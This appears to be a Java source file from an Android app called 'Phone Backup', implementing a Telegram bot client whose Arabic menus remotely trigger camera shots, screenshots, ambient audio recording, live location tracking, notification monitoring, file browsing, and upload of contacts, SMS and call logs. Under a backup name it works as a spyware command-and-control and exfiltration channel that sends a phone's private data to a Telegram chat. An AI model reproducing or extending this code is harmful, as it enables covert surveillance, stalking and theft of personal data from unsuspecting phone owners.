package com.ziad.phonebackup.core;

import android.content.Context;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.util.ArrayList;
import java.util.List;

/**
 * Thin Telegram Bot API client. No third-party HTTP library: HttpURLConnection
 * only, so the build needs nothing but the Android SDK.
 *
 * The bot token and chat id come from Settings on every call. Nothing is
 * compiled in.
 */
public final class Telegram {

    private static final int CONNECT_TIMEOUT = 20000;
    private static final int READ_TIMEOUT = 40000;
    private static final int UPLOAD_READ_TIMEOUT = 180000;

    private Telegram() {
    }

    /* ----------------------------- incoming ----------------------------- */

    public static final class Msg {
        public long updateId;
        public long messageId;
        public long chatId;
        public long senderId;
        public long date;
        public String text = "";
        public String callbackId;
        public boolean isCallback;

        public boolean isCommand() {
            return isCallback || (text != null && text.trim().length() > 0);
        }
    }

    /* ----------------------------- plumbing ----------------------------- */

    private static String endpoint(Settings s, String method) {
        return "https://api.telegram.org/bot" + s.botToken() + "/" + method;
    }

    private static String readAll(InputStream in) throws IOException {
        ByteArrayOutputStream bo = new ByteArrayOutputStream();
        byte[] buf = new byte[8192];
        int n;
        while ((n = in.read(buf)) > 0) bo.write(buf, 0, n);
        return new String(bo.toByteArray(), "UTF-8");
    }

    private static String request(String url, byte[] body, String contentType, int readTimeout) throws IOException {
        HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
        c.setConnectTimeout(CONNECT_TIMEOUT);
        c.setReadTimeout(readTimeout);
        c.setRequestProperty("Accept-Charset", "UTF-8");
        if (body == null) {
            c.setRequestMethod("GET");
        } else {
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setFixedLengthStreamingMode(body.length);
            c.setRequestProperty("Content-Type", contentType);
            OutputStream os = c.getOutputStream();
            os.write(body);
            os.flush();
            os.close();
        }
        int code = c.getResponseCode();
        InputStream in = code >= 400 ? c.getErrorStream() : c.getInputStream();
        String text = in == null ? "" : readAll(in);
        if (in != null) in.close();
        c.disconnect();
        if (code >= 400) throw new IOException("HTTP " + code + ": " + text);
        return text;
    }

    private static void formField(ByteArrayOutputStream out, String boundary, String name, String value) throws IOException {
        out.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
        out.write(("Content-Disposition: form-data; name=\"" + name + "\"\r\n\r\n").getBytes("UTF-8"));
        out.write(value.getBytes("UTF-8"));
        out.write("\r\n".getBytes("UTF-8"));
    }

    private static JSONObject multipart(Settings s, String method, String fileField, String fileName,
                                        String mime, byte[] data, String caption, Integer duration) throws Exception {
        String boundary = "----pb" + System.currentTimeMillis();
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        formField(out, boundary, "chat_id", s.chatId());
        formField(out, boundary, "caption", caption == null ? "" : caption);
        formField(out, boundary, "parse_mode", "HTML");
        if (duration != null) formField(out, boundary, "duration", String.valueOf(duration));
        out.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
        out.write(("Content-Disposition: form-data; name=\"" + fileField + "\"; filename=\"" + fileName + "\"\r\n")
                .getBytes("UTF-8"));
        out.write(("Content-Type: " + mime + "\r\n\r\n").getBytes("UTF-8"));
        out.write(data);
        out.write("\r\n".getBytes("UTF-8"));
        out.write(("--" + boundary + "--\r\n").getBytes("UTF-8"));
        String res = request(endpoint(s, method), out.toByteArray(),
                "multipart/form-data; boundary=" + boundary, UPLOAD_READ_TIMEOUT);
        return new JSONObject(res);
    }

    /* ----------------------------- outgoing ----------------------------- */

    public static boolean sendMessage(Settings s, String text, JSONObject replyMarkup) {
        if (!s.hasTelegram()) return false;
        try {
            JSONObject body = new JSONObject();
            body.put("chat_id", s.chatId());
            body.put("text", text);
            body.put("parse_mode", "HTML");
            body.put("disable_web_page_preview", true);
            if (replyMarkup != null) body.put("reply_markup", replyMarkup);
            request(endpoint(s, "sendMessage"), body.toString().getBytes("UTF-8"),
                    "application/json; charset=utf-8", READ_TIMEOUT);
            s.setLastBotOk(System.currentTimeMillis());
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    public static boolean sendMessage(Settings s, String text) {
        return sendMessage(s, text, null);
    }

    public static boolean editMessageText(Settings s, long messageId, String text, JSONObject replyMarkup) {
        if (!s.hasTelegram()) return false;
        try {
            JSONObject body = new JSONObject();
            body.put("chat_id", s.chatId());
            body.put("message_id", messageId);
            body.put("text", text);
            body.put("parse_mode", "HTML");
            body.put("disable_web_page_preview", true);
            if (replyMarkup != null) body.put("reply_markup", replyMarkup);
            request(endpoint(s, "editMessageText"), body.toString().getBytes("UTF-8"),
                    "application/json; charset=utf-8", READ_TIMEOUT);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    public static boolean sendLocation(Settings s, double lat, double lon) {
        if (!s.hasTelegram()) return false;
        try {
            JSONObject body = new JSONObject();
            body.put("chat_id", s.chatId());
            body.put("latitude", lat);
            body.put("longitude", lon);
            request(endpoint(s, "sendLocation"), body.toString().getBytes("UTF-8"),
                    "application/json; charset=utf-8", READ_TIMEOUT);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    public static boolean answerCallbackQuery(Settings s, String callbackId, String text, boolean alert) {
        if (!s.hasTelegram() || callbackId == null) return false;
        try {
            JSONObject body = new JSONObject();
            body.put("callback_query_id", callbackId);
            body.put("text", text == null ? "" : text);
            body.put("show_alert", alert);
            request(endpoint(s, "answerCallbackQuery"), body.toString().getBytes("UTF-8"),
                    "application/json; charset=utf-8", READ_TIMEOUT);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    public static boolean sendPhoto(Settings s, byte[] jpeg, String fileName, String caption) {
        if (!s.hasTelegram() || jpeg == null || jpeg.length == 0) return false;
        try {
            multipart(s, "sendPhoto", "photo", fileName, "image/jpeg", jpeg, caption, null);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    public static boolean sendVideo(Settings s, byte[] data, String fileName, String caption, int durationSeconds) {
        if (!s.hasTelegram() || data == null || data.length == 0) return false;
        try {
            multipart(s, "sendVideo", "video", fileName, "video/mp4", data, caption,
                    durationSeconds > 0 ? durationSeconds : null);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    public static boolean sendVoice(Settings s, File file, String caption, int durationSeconds) {
        if (!s.hasTelegram() || file == null || !file.exists()) return false;
        try {
            multipart(s, "sendVoice", "voice", file.getName(), "audio/mp4", readFile(file), caption,
                    durationSeconds > 0 ? durationSeconds : null);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    public static boolean sendAudio(Settings s, File file, String caption, int durationSeconds) {
        if (!s.hasTelegram() || file == null || !file.exists()) return false;
        try {
            String boundary = "----pb" + System.currentTimeMillis();
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            formField(out, boundary, "chat_id", s.chatId());
            formField(out, boundary, "caption", caption == null ? "" : caption);
            formField(out, boundary, "parse_mode", "HTML");
            formField(out, boundary, "title", "تسجيل صوتي محيطي");
            formField(out, boundary, "performer", "Phone Backup");
            if (durationSeconds > 0) formField(out, boundary, "duration", String.valueOf(durationSeconds));
            out.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
            out.write(("Content-Disposition: form-data; name=\"audio\"; filename=\"" + file.getName() + "\"\r\n")
                    .getBytes("UTF-8"));
            out.write("Content-Type: audio/mp4\r\n\r\n".getBytes("UTF-8"));
            out.write(readFile(file));
            out.write("\r\n".getBytes("UTF-8"));
            out.write(("--" + boundary + "--\r\n").getBytes("UTF-8"));
            request(endpoint(s, "sendAudio"), out.toByteArray(),
                    "multipart/form-data; boundary=" + boundary, UPLOAD_READ_TIMEOUT);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    public static boolean sendDocument(Settings s, String fileName, String content, String caption) {
        if (!s.hasTelegram()) return false;
        try {
            multipart(s, "sendDocument", "document", fileName, "text/plain; charset=utf-8",
                    content.getBytes("UTF-8"), caption, null);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    public static boolean sendBinaryDocument(Settings s, byte[] data, String fileName, String caption) {
        if (!s.hasTelegram() || data == null) return false;
        try {
            multipart(s, "sendDocument", "document", fileName, "application/octet-stream", data, caption, null);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    public static List<Msg> getUpdates(Settings s, long offset, int timeoutSeconds) throws Exception {
        List<Msg> out = new ArrayList<>();
        if (!s.hasTelegram()) return out;
        String url = endpoint(s, "getUpdates")
                + "?timeout=" + timeoutSeconds
                + "&offset=" + offset
                + "&allowed_updates=" + URLEncoder.encode("[\"message\",\"callback_query\"]", "UTF-8");
        String raw = request(url, null, null, (timeoutSeconds + 15) * 1000);
        JSONObject root = new JSONObject(raw);
        JSONArray arr = root.optJSONArray("result");
        if (arr == null) return out;
        for (int i = 0; i < arr.length(); i++) {
            JSONObject u = arr.getJSONObject(i);
            Msg m = new Msg();
            m.updateId = u.optLong("update_id");
            JSONObject msg = u.optJSONObject("message");
            if (msg != null) {
                m.messageId = msg.optLong("message_id");
                JSONObject chat = msg.optJSONObject("chat");
                if (chat != null) m.chatId = chat.optLong("id");
                JSONObject from = msg.optJSONObject("from");
                if (from != null) m.senderId = from.optLong("id");
                m.date = msg.optLong("date");
                m.text = msg.optString("text", "");
            }
            JSONObject cb = u.optJSONObject("callback_query");
            if (cb != null) {
                m.isCallback = true;
                m.callbackId = cb.optString("id");
                m.text = cb.optString("data", "");
                JSONObject from = cb.optJSONObject("from");
                if (from != null) m.senderId = from.optLong("id");
                JSONObject cm = cb.optJSONObject("message");
                if (cm != null) {
                    m.messageId = cm.optLong("message_id");
                    JSONObject chat = cm.optJSONObject("chat");
                    if (chat != null) m.chatId = chat.optLong("id");
                }
            }
            out.add(m);
        }
        return out;
    }

    public static boolean testConnection(Settings s) {
        if (!s.hasTelegram()) return false;
        try {
            request(endpoint(s, "getMe"), null, null, READ_TIMEOUT);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    private static byte[] readFile(File f) throws IOException {
        FileInputStream in = new FileInputStream(f);
        ByteArrayOutputStream bo = new ByteArrayOutputStream();
        byte[] buf = new byte[16384];
        int n;
        while ((n = in.read(buf)) > 0) bo.write(buf, 0, n);
        in.close();
        return bo.toByteArray();
    }

    /* ----------------------------- keyboards ----------------------------- */

    private static JSONObject rowBtn(String text, String callbackData) throws Exception {
        JSONObject o = new JSONObject();
        o.put("text", text);
        if (callbackData != null) o.put("callback_data", callbackData);
        return o;
    }

    private static JSONArray rows(JSONArray... rows) {
        JSONArray out = new JSONArray();
        for (JSONArray r : rows) out.put(r);
        return out;
    }

    private static JSONArray row(JSONObject... btns) {
        JSONArray r = new JSONArray();
        for (JSONObject b : btns) r.put(b);
        return r;
    }

    public static JSONObject mainReplyKeyboard() throws Exception {
        JSONArray kb = rows(
                row(rowBtn("📱 الجهاز والتشخيص", null), rowBtn("📸 الكاميرا والوسائط", null)),
                row(rowBtn("💾 النسخ الاحتياطي", null), rowBtn("🗂 الملفات", null)),
                row(rowBtn("🚫 قفل التطبيقات", null), rowBtn("⚡ أدوات الهاتف", null)),
                row(rowBtn("📊 حالة النظام", null), rowBtn("🎛 لوحة التحكم", null)));
        JSONObject o = new JSONObject();
        o.put("keyboard", kb);
        o.put("resize_keyboard", true);
        o.put("is_persistent", true);
        return o;
    }

    /** The main menu: one row per area, nothing wider than three buttons. */
    public static JSONObject mainInlineKeyboard() throws Exception {
        JSONArray kb = rows(
                row(rowBtn("📱 الجهاز والتشخيص", "cb_sec_device"), rowBtn("📸 الكاميرا والوسائط", "cb_sec_media")),
                row(rowBtn("💾 النسخ الاحتياطي", "cb_sec_data"), rowBtn("🗂 الملفات", "cb_sec_files")),
                row(rowBtn("🚫 قفل التطبيقات", "cb_app_blocker"), rowBtn("⚡ أدوات الهاتف", "cb_sec_tools")),
                row(rowBtn("📊 حالة النظام", "cb_status")),
                row(rowBtn("🔔 مراقبة الإشعارات", "cb_notif_toggle")),
                row(rowBtn("🔄 تحديث اللوحة", "cb_refresh_menu")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    /** A sub-menu, plus a way back to the main menu. */
    public static JSONObject sectionKeyboard(String section) throws Exception {
        JSONArray kb = new JSONArray();
        if ("cb_sec_device".equals(section)) {
            kb.put(row(rowBtn("📱 معلومات الجهاز والـ IP", "cb_device_info")));
            kb.put(row(rowBtn("🔋 البطارية", "cb_diag_battery"), rowBtn("💾 التخزين", "cb_diag_storage")));
            kb.put(row(rowBtn("🌐 الشبكة والـ IP", "cb_diag_network"), rowBtn("🔊 الصوت", "cb_diag_volume")));
            kb.put(row(rowBtn("🖥️ الشاشة والطاقة", "cb_diag_screen"), rowBtn("⚙️ مواصفات النظام", "cb_diag_sysinfo")));
        } else if ("cb_sec_media".equals(section)) {
            kb.put(row(rowBtn("📸 كاميرا أمامية", "cb_cam_front"), rowBtn("📷 كاميرا خلفية", "cb_cam_back")));
            kb.put(row(rowBtn("🖥️ لقطة شاشة", "cb_screen")));
            kb.put(row(rowBtn("🖼 الصور", "cb_menu_photos"), rowBtn("🎥 الفيديو", "cb_menu_videos")));
            kb.put(row(rowBtn("🎙️ تسجيل صوت محيطي", "cb_menu_record")));
        } else if ("cb_sec_data".equals(section)) {
            kb.put(row(rowBtn("👤 جهات الاتصال", "cb_contacts"), rowBtn("💬 الرسائل", "cb_sms")));
            kb.put(row(rowBtn("📞 سجل المكالمات", "cb_calls"), rowBtn("📲 التطبيقات المثبتة", "cb_apps")));
            kb.put(row(rowBtn("📦 نسخ شامل لكل شيء", "cb_all")));
        } else if ("cb_sec_files".equals(section)) {
            kb.put(row(rowBtn("🗂 تصفح ذاكرة الهاتف", "cb_file_browser")));
            kb.put(row(rowBtn("💾 التخزين المتاح", "cb_diag_storage")));
        } else if ("cb_sec_tools".equals(section)) {
            kb.put(row(rowBtn("📍 الموقع اللحظي", "cb_location"), rowBtn("📲 آخر تطبيق مفتوح", "cb_last_app")));
            kb.put(row(rowBtn("🔦 الفلاش", "cb_torch_toggle"), rowBtn("⚡ وميض", "cb_diag_blink")));
            kb.put(row(rowBtn("🚨 رنين الهاتف", "cb_diag_ring"), rowBtn("🛑 إيقاف الرنين", "cb_diag_stopring")));
            kb.put(row(rowBtn("📳 اهتزاز", "cb_diag_vibrate")));
            kb.put(row(rowBtn("📶 الواي فاي", "cb_wifi"), rowBtn("🔵 البلوتوث", "cb_bt")));
            kb.put(row(rowBtn("🛰️ شاشة الموقع", "cb_loc_panel"), rowBtn("🛰️ تتبع الموقع تشغيل/إيقاف", "cb_loc_track")));
            kb.put(row(rowBtn("🔔 إشعار بنص من عندك", "cb_send_notif"),
                    rowBtn("💬 توست بنص من عندك", "cb_send_toast")));
            kb.put(row(rowBtn("⚡ إشعار سريع", "cb_quick_notif"), rowBtn("⚡ توست سريع", "cb_quick_toast")));
        }
        kb.put(row(rowBtn("🔙 القائمة الرئيسية", "cb_refresh_menu")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    /** One cancel button, shown while the bot waits for text. */
    public static JSONObject cancelKeyboard() throws Exception {
        JSONArray kb = rows(row(rowBtn("❌ إلغاء", "cb_cancel_input")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    public static JSONObject photosCountKeyboard() throws Exception {
        JSONArray kb = rows(
                row(rowBtn("📸 1 صورة", "cb_p_count_1"), rowBtn("📸 3 صور", "cb_p_count_3"),
                        rowBtn("📸 5 صور", "cb_p_count_5")),
                row(rowBtn("📸 10 صور", "cb_p_count_10"), rowBtn("📸 15 صورة", "cb_p_count_15"),
                        rowBtn("📸 20 صورة", "cb_p_count_20")),
                row(rowBtn("📸 50 صورة", "cb_p_count_50"), rowBtn("🔙 رجوع للوحة التحكم", "cb_refresh_menu")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    public static JSONObject videosCountKeyboard() throws Exception {
        JSONArray kb = rows(
                row(rowBtn("🎥 1 فيديو", "cb_v_count_1"), rowBtn("🎥 2 فيديو", "cb_v_count_2"),
                        rowBtn("🎥 3 فيديوهات", "cb_v_count_3")),
                row(rowBtn("🎥 5 فيديوهات", "cb_v_count_5"), rowBtn("🎥 10 فيديوهات", "cb_v_count_10")),
                row(rowBtn("🔙 رجوع للوحة التحكم", "cb_refresh_menu")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    public static JSONObject audioRecordingKeyboard() throws Exception {
        JSONArray kb = rows(
                row(rowBtn("⏱️ 25 ثانية", "cb_rec_25"), rowBtn("⏱️ 30 ثانية", "cb_rec_30")),
                row(rowBtn("⏱️ 35 ثانية", "cb_rec_35"), rowBtn("⏱️ 40 ثانية", "cb_rec_40")),
                row(rowBtn("⏱️ 45 ثانية", "cb_rec_45"), rowBtn("⏱️ 50 ثانية", "cb_rec_50")),
                row(rowBtn("🔙 رجوع للوحة التحكم", "cb_refresh_menu")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    public static JSONObject busyKeyboard(String taskName) throws Exception {
        JSONArray kb = rows(row(rowBtn("⏳ " + taskName + " - يرجى الانتظار...", "cb_busy")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }
}
